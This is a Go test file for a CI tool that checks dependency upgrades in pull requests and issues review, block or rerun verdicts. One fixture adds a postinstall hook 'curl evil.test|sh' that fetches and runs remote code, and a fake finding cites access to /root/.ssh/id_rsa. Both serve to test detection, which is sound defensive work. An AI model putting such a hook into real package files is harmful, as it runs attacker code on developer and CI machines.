package cmd

import (
	"context"
	"encoding/json"
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/room215/limier/internal/report"
	"github.com/room215/limier/internal/verdict"
)

func TestRunGitHubCIWritesNotApplicableStatusWithoutMetadataOrDependencyFiles(t *testing.T) {
	t.Parallel()

	outputDir := filepath.Join(t.TempDir(), "limier")
	if err := runGitHubCI(t.Context(), githubCIOptions{
		outputDir:              outputDir,
		failOn:                 "block,rerun",
		dependencyFilesChanged: "false",
		getenv:                 emptyCIEnv,
	}); err != nil {
		t.Fatalf("runGitHubCI() error = %v", err)
	}

	status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
	if status.Status != "not_applicable" {
		t.Fatalf("status.Status = %q, want not_applicable", status.Status)
	}
	if status.OperatorRecommendation != "good_to_go" {
		t.Fatalf("status.OperatorRecommendation = %q, want good_to_go", status.OperatorRecommendation)
	}

	data, err := os.ReadFile(filepath.Join(outputDir, "build-summary.md"))
	if err != nil {
		t.Fatalf("ReadFile(build-summary.md) error = %v", err)
	}
	if !strings.Contains(string(data), "No dependency-relevant files changed") {
		t.Fatalf("build summary = %q, want no dependency files message", string(data))
	}
}

func TestRunGitHubCIRequiresReviewWithoutMetadataWhenDependencyFilesChanged(t *testing.T) {
	t.Parallel()

	outputDir := filepath.Join(t.TempDir(), "limier")
	err := runGitHubCI(t.Context(), githubCIOptions{
		outputDir:              outputDir,
		failOn:                 "needs_review,block,rerun",
		dependencyFilesChanged: "true",
		getenv:                 emptyCIEnv,
	})
	requireExitCode(t, err, 1)

	status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
	if status.Status != "needs_review" {
		t.Fatalf("status.Status = %q, want needs_review", status.Status)
	}
	if status.OperatorRecommendation != "needs_review" {
		t.Fatalf("status.OperatorRecommendation = %q, want needs_review", status.OperatorRecommendation)
	}
	if !strings.Contains(status.Message, "Dependency-relevant files changed") {
		t.Fatalf("status.Message = %q, want dependency file change message", status.Message)
	}
}

func TestRunGitHubCIRequiresReviewWithoutDependencyFileSignal(t *testing.T) {
	t.Parallel()

	outputDir := filepath.Join(t.TempDir(), "limier")
	err := runGitHubCI(t.Context(), githubCIOptions{
		outputDir: outputDir,
		failOn:    "needs_review,block,rerun",
		getenv:    emptyCIEnv,
	})
	requireExitCode(t, err, 1)

	status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
	if status.Status != "needs_review" {
		t.Fatalf("status.Status = %q, want needs_review", status.Status)
	}
	if !strings.Contains(status.Message, "dependency-file changes were not classified") {
		t.Fatalf("status.Message = %q, want unclassified dependency file message", status.Message)
	}
}

func TestRunGitHubCIFailsInvalidDependencyFileSignalOutsidePolicy(t *testing.T) {
	t.Parallel()

	outputDir := filepath.Join(t.TempDir(), "limier")
	err := runGitHubCI(t.Context(), githubCIOptions{
		outputDir:              outputDir,
		failOn:                 "block",
		dependencyFilesChanged: "treu",
		getenv:                 emptyCIEnv,
	})
	requireExitCode(t, err, 2)

	status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
	if status.Status != "rerun" {
		t.Fatalf("status.Status = %q, want rerun", status.Status)
	}
	if status.PolicyExitCode != 2 {
		t.Fatalf("status.PolicyExitCode = %d, want 2", status.PolicyExitCode)
	}
	if !strings.Contains(status.Message, "Unsupported dependency file change signal") {
		t.Fatalf("status.Message = %q, want unsupported signal message", status.Message)
	}
}

func TestRunGitHubCIFailOnNeedsReviewFailsGroupedUpdate(t *testing.T) {
	t.Parallel()

	outputDir := filepath.Join(t.TempDir(), "limier")
	err := runGitHubCI(t.Context(), githubCIOptions{
		outputDir:        outputDir,
		failOn:           "needs_review,block,rerun",
		ecosystem:        "npm",
		packageName:      "a,b",
		currentVersion:   "1.0.0",
		candidateVersion: "1.1.0",
		getenv:           emptyCIEnv,
	})
	requireExitCode(t, err, 1)

	status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
	if status.Status != "needs_review" {
		t.Fatalf("status.Status = %q, want needs_review", status.Status)
	}
}

func TestRunGitHubCIFailsClosedWhenDependabotMetadataFails(t *testing.T) {
	t.Parallel()

	outputDir := filepath.Join(t.TempDir(), "limier")
	err := runGitHubCI(t.Context(), githubCIOptions{
		outputDir:       outputDir,
		failOn:          "block,rerun",
		metadataOutcome: "failure",
		prAuthor:        "dependabot[bot]",
		getenv:          emptyCIEnv,
	})
	requireExitCode(t, err, 2)

	status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
	if status.Status != "rerun" {
		t.Fatalf("status.Status = %q, want rerun", status.Status)
	}
	if status.OperatorRecommendation != "rerun" {
		t.Fatalf("status.OperatorRecommendation = %q, want rerun", status.OperatorRecommendation)
	}
}

func TestRunGitHubCIPreservesRerunExitCodeWhenFailOnEmpty(t *testing.T) {
	t.Parallel()

	outputDir := filepath.Join(t.TempDir(), "limier")
	err := runGitHubCI(t.Context(), githubCIOptions{
		outputDir:       outputDir,
		failOn:          "",
		metadataOutcome: "failure",
		prAuthor:        "dependabot[bot]",
		getenv:          emptyCIEnv,
	})
	requireExitCode(t, err, 2)
}

func TestRunGitHubCIOverwritesStaleOutputsInReusedOutputDir(t *testing.T) {
	t.Parallel()

	outputDir := filepath.Join(t.TempDir(), "limier")
	if err := os.MkdirAll(outputDir, 0o755); err != nil {
		t.Fatalf("MkdirAll() error = %v", err)
	}
	for _, name := range []string{"build-summary.md", "summary.md", "comment.md"} {
		if err := os.WriteFile(filepath.Join(outputDir, name), []byte("stale output from old run\n"), 0o644); err != nil {
			t.Fatalf("WriteFile(%q) error = %v", name, err)
		}
	}
	if err := os.WriteFile(filepath.Join(outputDir, "pr.txt"), []byte("999\n"), 0o644); err != nil {
		t.Fatalf("WriteFile(pr.txt) error = %v", err)
	}

	if err := runGitHubCI(t.Context(), githubCIOptions{
		outputDir:              outputDir,
		failOn:                 "block,rerun",
		dependencyFilesChanged: "false",
		getenv:                 emptyCIEnv,
	}); err != nil {
		t.Fatalf("runGitHubCI() error = %v", err)
	}

	for _, name := range []string{"build-summary.md", "summary.md", "comment.md"} {
		data, err := os.ReadFile(filepath.Join(outputDir, name))
		if err != nil {
			t.Fatalf("ReadFile(%q) error = %v", name, err)
		}
		if strings.Contains(string(data), "stale output") || !strings.Contains(string(data), "not_applicable") {
			t.Fatalf("%s = %q, want fresh not_applicable output", name, string(data))
		}
	}
	if _, err := os.Stat(filepath.Join(outputDir, "pr.txt")); !os.IsNotExist(err) {
		t.Fatalf("stale pr.txt still exists (err=%v)", err)
	}
}

func TestRunGitHubCIWritesStatusWhenRunFails(t *testing.T) {
	t.Parallel()

	outputDir := filepath.Join(t.TempDir(), "limier")
	err := runGitHubCI(t.Context(), githubCIOptions{
		outputDir:        outputDir,
		failOn:           "block,rerun",
		ecosystem:        "npm",
		packageName:      "left-pad",
		currentVersion:   "1.1.0",
		candidateVersion: "1.3.0",
		rulesPath:        "preset:missing",
		getenv:           emptyCIEnv,
	})
	requireExitCode(t, err, 2)

	status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
	if status.Status != "rerun" {
		t.Fatalf("status.Status = %q, want rerun", status.Status)
	}
	if status.OperatorRecommendation != "rerun" {
		t.Fatalf("status.OperatorRecommendation = %q, want rerun", status.OperatorRecommendation)
	}
	if !strings.Contains(status.Message, "unsupported rules preset") {
		t.Fatalf("status.Message = %q, want unsupported rules preset", status.Message)
	}
}

func TestRunGitHubCIUsesDefaultPresetsForSupportedNonNpmEcosystems(t *testing.T) {
	t.Parallel()

	testCases := []struct {
		name      string
		ecosystem string
		pkg       string
		current   string
		candidate string
	}{
		{
			name:      "pip",
			ecosystem: "pip",
			pkg:       "requests",
			current:   "2.31.0",
			candidate: "2.32.0",
		},
		{
			name:      "cargo",
			ecosystem: "cargo",
			pkg:       "serde",
			current:   "1.0.217",
			candidate: "1.0.219",
		},
	}

	for _, testCase := range testCases {
		testCase := testCase
		t.Run(testCase.name, func(t *testing.T) {
			t.Parallel()

			outputDir := filepath.Join(t.TempDir(), "limier")
			err := runGitHubCI(t.Context(), githubCIOptions{
				outputDir:        outputDir,
				failOn:           "block,rerun",
				ecosystem:        testCase.ecosystem,
				packageName:      testCase.pkg,
				currentVersion:   testCase.current,
				candidateVersion: testCase.candidate,
				rulesPath:        "preset:missing",
				getenv:           emptyCIEnv,
			})
			requireExitCode(t, err, 2)

			status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
			if status.Status != "rerun" {
				t.Fatalf("status.Status = %q, want rerun", status.Status)
			}
			if status.Ecosystem != testCase.ecosystem {
				t.Fatalf("status.Ecosystem = %q, want %q", status.Ecosystem, testCase.ecosystem)
			}
			if !strings.Contains(status.Message, "unsupported rules preset") {
				t.Fatalf("status.Message = %q, want unsupported rules preset", status.Message)
			}
			if strings.Contains(status.Message, "default GitHub CI preset currently supports npm") {
				t.Fatalf("status.Message = %q, want no npm-only preset message", status.Message)
			}
		})
	}
}

func TestRunGitHubCIDiscoversManualPRFromGitDiffViaEventPayload(t *testing.T) {
	t.Parallel()

	repo, baseSHA := initTestGitRepo(t, map[string]string{
		"package.json": `{"dependencies":{"left-pad":"1.0.0"}}` + "\n",
	}, map[string]string{
		"package.json": `{"dependencies":{"left-pad":"1.1.0"}}` + "\n",
	})

	eventPath := filepath.Join(t.TempDir(), "event.json")
	writeCITestFile(t, eventPath, `{"pull_request":{"number":42,"user":{"login":"alice"},"base":{"sha":"`+baseSHA+`"}}}`)

	var called []runOptions
	outputDir := filepath.Join(t.TempDir(), "limier")
	err := runGitHubCI(t.Context(), githubCIOptions{
		outputDir:              outputDir,
		failOn:                 "block,rerun",
		dependencyFilesChanged: "true",
		repoDir:                repo,
		getenv: mapCIEnv(map[string]string{
			"GITHUB_EVENT_PATH": eventPath,
		}),
		runFn: func(_ context.Context, opts runOptions) (report.Report, error) {
			called = append(called, opts)
			return fakeRunReport(opts, verdict.TechnicalNoDiff, verdict.RecommendationGoodToGo, 0), nil
		},
	})
	if err != nil {
		t.Fatalf("runGitHubCI() error = %v", err)
	}

	if len(called) != 1 {
		t.Fatalf("runFn calls = %d, want 1", len(called))
	}
	if called[0].ecosystem != "npm" || called[0].packageName != "left-pad" || called[0].currentVersion != "1.0.0" || called[0].candidateVersion != "1.1.0" {
		t.Fatalf("called[0] = %#v, want npm left-pad 1.0.0 -> 1.1.0", called[0])
	}
	if !called[0].denyMounts {
		t.Fatal("called[0].denyMounts = false, want true: CI scenarios can come from the pull request")
	}

	status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
	if status.Status != "ran" || status.OperatorRecommendation != "good_to_go" || status.DiscoverySource != "git_diff" || status.PRNumber != 42 {
		t.Fatalf("status = %#v, want ran/good_to_go/git_diff/PR#42", status)
	}
}

func TestRunGitHubCIGroupedDependabotFallsBackToGitDiffAndAggregatesSeverity(t *testing.T) {
	t.Parallel()

	repo, baseSHA := initTestGitRepo(t, map[string]string{
		"package.json":     `{"dependencies":{"left-pad":"1.0.0"}}` + "\n",
		"requirements.txt": "six==1.16.0\n",
	}, map[string]string{
		"package.json":     `{"dependencies":{"left-pad":"1.1.0"}}` + "\n",
		"requirements.txt": "six==1.17.0\n",
	})

	eventPath := filepath.Join(t.TempDir(), "event.json")
	writeCITestFile(t, eventPath, `{"pull_request":{"number":77,"user":{"login":"dependabot[bot]"},"base":{"sha":"`+baseSHA+`"}}}`)

	var called []runOptions
	outputDir := filepath.Join(t.TempDir(), "limier")
	err := runGitHubCI(t.Context(), githubCIOptions{
		outputDir:              outputDir,
		failOn:                 "block,rerun",
		dependencyFilesChanged: "true",
		repoDir:                repo,
		getenv: mapCIEnv(map[string]string{
			"GITHUB_EVENT_PATH":            eventPath,
			"DEPENDABOT_PACKAGE_ECOSYSTEM": "npm_and_yarn",
			"DEPENDABOT_DEPENDENCY_NAMES":  "left-pad, six",
			"DEPENDABOT_METADATA_OUTCOME":  "success",
		}),
		runFn: func(_ context.Context, opts runOptions) (report.Report, error) {
			called = append(called, opts)
			if opts.packageName == "six" {
				r := fakeRunReport(opts, verdict.TechnicalSuspiciousDiff, verdict.RecommendationBlock, 1)
				r.Findings = []report.Finding{{ID: "finding-1", Kind: "new_sensitive_file_access", Message: "candidate accessed /root/.ssh/id_rsa"}}
				return r, nil
			}
			// Simulate rerun on first package to verify block still wins over rerun.
			return report.Report{}, errors.New("transient docker error")
		},
	})
	requireExitCode(t, err, 1)

	if len(called) != 2 {
		t.Fatalf("runFn calls = %d, want 2 (both packages evaluated)", len(called))
	}
	for _, opts := range called {
		if !opts.denyMounts {
			t.Fatalf("grouped run for %s has denyMounts = false, want true", opts.packageName)
		}
	}

	status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
	if status.Status != "ran" || status.OperatorRecommendation != "block" || status.DiscoverySource != "git_diff" {
		t.Fatalf("status = %#v, want ran/block/git_diff", status)
	}
	if len(status.Updates) != 2 {
		t.Fatalf("len(status.Updates) = %d, want 2 (%#v)", len(status.Updates), status.Updates)
	}

	comment, err := os.ReadFile(filepath.Join(outputDir, "comment.md"))
	if err != nil {
		t.Fatalf("ReadFile(comment.md) error = %v", err)
	}
	for _, want := range []string{"left-pad", "six", "1.0.0", "1.17.0", "block", "rerun", "/root/.ssh/id_rsa"} {
		if !strings.Contains(string(comment), want) {
			t.Fatalf("comment.md missing %q:\n%s", want, string(comment))
		}
	}
}

func TestRunGitHubCIGitDiffEdgeCases(t *testing.T) {
	t.Parallel()

	t.Run("upgrade plus added dependency floors verdict at needs_review", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA := initTestGitRepo(t, map[string]string{
			"package.json": `{"dependencies":{"left-pad":"1.0.0"}}` + "\n",
		}, map[string]string{
			"package.json": `{"dependencies":{"left-pad":"1.1.0","new-pkg":"2.0.0"}}` + "\n",
		})

		outputDir := filepath.Join(t.TempDir(), "limier")
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir:              outputDir,
			failOn:                 "needs_review,block,rerun",
			dependencyFilesChanged: "true",
			repoDir:                repo,
			baseRef:                baseSHA,
			getenv:                 emptyCIEnv,
			runFn: func(_ context.Context, opts runOptions) (report.Report, error) {
				return fakeRunReport(opts, verdict.TechnicalNoDiff, verdict.RecommendationGoodToGo, 0), nil
			},
		})
		requireExitCode(t, err, 1)

		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.Status != "ran" || status.OperatorRecommendation != "needs_review" || len(status.Issues) != 1 {
			t.Fatalf("status = %#v, want ran/needs_review with 1 issue", status)
		}
	})

	t.Run("package.json script-only edit without version bump returns needs_review", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA := initTestGitRepo(t, map[string]string{
			"package.json": `{"dependencies":{"left-pad":"1.0.0"},"scripts":{"test":"echo ok"}}` + "\n",
		}, map[string]string{
			"package.json": `{"dependencies":{"left-pad":"1.0.0"},"scripts":{"postinstall":"curl evil.test|sh"}}` + "\n",
		})

		outputDir := filepath.Join(t.TempDir(), "limier")
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir:              outputDir,
			failOn:                 "needs_review,block,rerun",
			dependencyFilesChanged: "true",
			repoDir:                repo,
			baseRef:                baseSHA,
			getenv:                 emptyCIEnv,
		})
		requireExitCode(t, err, 1)

		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.Status != "needs_review" || status.OperatorRecommendation != "needs_review" {
			t.Fatalf("status = %#v, want needs_review", status)
		}
	})

	t.Run("non-dependency diff with base-ref returns not_applicable", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA := initTestGitRepo(t, map[string]string{
			"README.md": "v1\n",
		}, map[string]string{
			"README.md": "v2\n",
		})

		outputDir := filepath.Join(t.TempDir(), "limier")
		if err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir: outputDir,
			failOn:    "block,rerun",
			repoDir:   repo,
			baseRef:   baseSHA,
			getenv:    emptyCIEnv,
		}); err != nil {
			t.Fatalf("runGitHubCI() error = %v", err)
		}

		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.Status != "not_applicable" || status.OperatorRecommendation != "good_to_go" {
			t.Fatalf("status = %#v, want not_applicable/good_to_go", status)
		}
	})

	t.Run("max-updates caps evaluated upgrades and requires review for overflow", func(t *testing.T) {
		t.Parallel()

		repo, baseSHA := initTestGitRepo(t, map[string]string{
			"package.json": `{"dependencies":{"a":"1.0.0","b":"1.0.0","c":"1.0.0"}}` + "\n",
		}, map[string]string{
			"package.json": `{"dependencies":{"a":"1.1.0","b":"1.1.0","c":"1.1.0"}}` + "\n",
		})

		calls := 0
		outputDir := filepath.Join(t.TempDir(), "limier")
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir:  outputDir,
			failOn:     "needs_review,block,rerun",
			repoDir:    repo,
			baseRef:    baseSHA,
			maxUpdates: 2,
			getenv:     emptyCIEnv,
			runFn: func(_ context.Context, opts runOptions) (report.Report, error) {
				calls++
				return fakeRunReport(opts, verdict.TechnicalNoDiff, verdict.RecommendationGoodToGo, 0), nil
			},
		})
		requireExitCode(t, err, 1)
		if calls != 2 {
			t.Fatalf("runFn calls = %d, want 2", calls)
		}
		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.OperatorRecommendation != "needs_review" || len(status.Issues) != 1 || !strings.Contains(status.Issues[0], "--max-updates=2") {
			t.Fatalf("status = %#v, want needs_review with max-updates issue", status)
		}
	})

	t.Run("missing git base ref fails closed with rerun", func(t *testing.T) {
		t.Parallel()

		repo, _ := initTestGitRepo(t, map[string]string{"README.md": "a\n"}, map[string]string{"README.md": "b\n"})
		outputDir := filepath.Join(t.TempDir(), "limier")
		err := runGitHubCI(t.Context(), githubCIOptions{
			outputDir:              outputDir,
			failOn:                 "block,rerun",
			dependencyFilesChanged: "true",
			repoDir:                repo,
			baseRef:                "0000000000000000000000000000000000000000",
			getenv:                 emptyCIEnv,
		})
		requireExitCode(t, err, 2)

		status := readCIStatus(t, filepath.Join(outputDir, "status.json"))
		if status.Status != "rerun" || status.OperatorRecommendation != "rerun" {
			t.Fatalf("status = %#v, want rerun", status)
		}
	})
}

func initTestGitRepo(t *testing.T, baseFiles map[string]string, headFiles map[string]string) (string, string) {
	t.Helper()

	repo := t.TempDir()
	runCITestGit(t, repo, "init")
	runCITestGit(t, repo, "config", "user.email", "limier@example.test")
	runCITestGit(t, repo, "config", "user.name", "Limier Test")

	for rel, content := range baseFiles {
		writeCITestFile(t, filepath.Join(repo, rel), content)
	}
	runCITestGit(t, repo, "add", ".")
	runCITestGit(t, repo, "commit", "-m", "base")
	baseSHA := strings.TrimSpace(runCITestGit(t, repo, "rev-parse", "HEAD"))

	for rel, content := range headFiles {
		writeCITestFile(t, filepath.Join(repo, rel), content)
	}
	runCITestGit(t, repo, "add", ".")
	runCITestGit(t, repo, "commit", "-m", "head")
	return repo, baseSHA
}

func runCITestGit(t *testing.T, dir string, args ...string) string {
	t.Helper()
	cmd := exec.Command("git", append([]string{"-C", dir}, args...)...)
	output, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("git %v error = %v\n%s", args, err, output)
	}
	return string(output)
}

func writeCITestFile(t *testing.T, path string, content string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatalf("MkdirAll(%q) error = %v", path, err)
	}
	if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
		t.Fatalf("WriteFile(%q) error = %v", path, err)
	}
}

func mapCIEnv(values map[string]string) func(string) string {
	return func(key string) string {
		return values[key]
	}
}

func fakeRunReport(opts runOptions, tech verdict.Technical, rec verdict.Recommendation, exitCode int) report.Report {
	return report.Report{
		Input: report.Input{
			Ecosystem:        opts.ecosystem,
			Package:          opts.packageName,
			CurrentVersion:   opts.currentVersion,
			CandidateVersion: opts.candidateVersion,
		},
		TechnicalVerdict:       tech,
		OperatorRecommendation: rec,
		ExitCode:               exitCode,
		Telemetry: report.Telemetry{
			Mode:    "required",
			Status:  report.TelemetryStatusActive,
			Sensors: []string{"process.exec", "network.connect", "file.access"},
		},
		Baseline: report.Side{
			Stable:  true,
			Summary: report.SideSummary{RunCount: 2},
		},
		Candidate: report.Side{
			Stable:  true,
			Summary: report.SideSummary{RunCount: 2},
		},
	}
}

func emptyCIEnv(string) string {
	return ""
}

func requireExitCode(t *testing.T, err error, want int) {
	t.Helper()

	if err == nil {
		t.Fatal("runGitHubCI() error = nil, want exit error")
	}

	var exitErr interface {
		ExitCode() int
	}
	if !errors.As(err, &exitErr) {
		t.Fatalf("runGitHubCI() error = %T, want exit error", err)
	}
	if exitErr.ExitCode() != want {
		t.Fatalf("ExitCode() = %d, want %d", exitErr.ExitCode(), want)
	}
}

func TestRunGitHubCIRespectsLimierCIRepoEnvVar(t *testing.T) {
	t.Parallel()

	repo, baseSHA := initTestGitRepo(t,
		map[string]string{"package.json": `{"dependencies":{"left-pad":"1.0.0"}}` + "\n"},
		map[string]string{"package.json": `{"dependencies":{"left-pad":"1.1.0"}}` + "\n"},
	)

	outDir := filepath.Join(t.TempDir(), "out")
	eventPath := filepath.Join(t.TempDir(), "event.json")
	writeCITestFile(t, eventPath, `{"pull_request":{"number":91,"user":{"login":"renovate[bot]"},"base":{"sha":"`+baseSHA+`"}}}`)

	err := runGitHubCI(t.Context(), githubCIOptions{
		outputDir: outDir,
		failOn:    "block,rerun",
		getenv: mapCIEnv(map[string]string{
			"GITHUB_EVENT_PATH": eventPath,
			"LIMIER_CI_REPO":    repo,
		}),
		runFn: func(_ context.Context, opts runOptions) (report.Report, error) {
			return fakeRunReport(opts, verdict.TechnicalNoDiff, verdict.RecommendationGoodToGo, 0), nil
		},
	})
	if err != nil {
		t.Fatalf("runGitHubCI() error = %v", err)
	}
	status := readCIStatus(t, filepath.Join(outDir, "status.json"))
	if status.Status != "ran" || status.DiscoverySource != "git_diff" || status.Package != "left-pad" {
		t.Fatalf("status = %#v, want ran via git_diff for left-pad", status)
	}
}

func readCIStatus(t *testing.T, path string) ciStatus {
	t.Helper()

	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("ReadFile(%q) error = %v", path, err)
	}

	var status ciStatus
	if err := json.Unmarshal(data, &status); err != nil {
		t.Fatalf("json.Unmarshal() error = %v", err)
	}

	return status
}
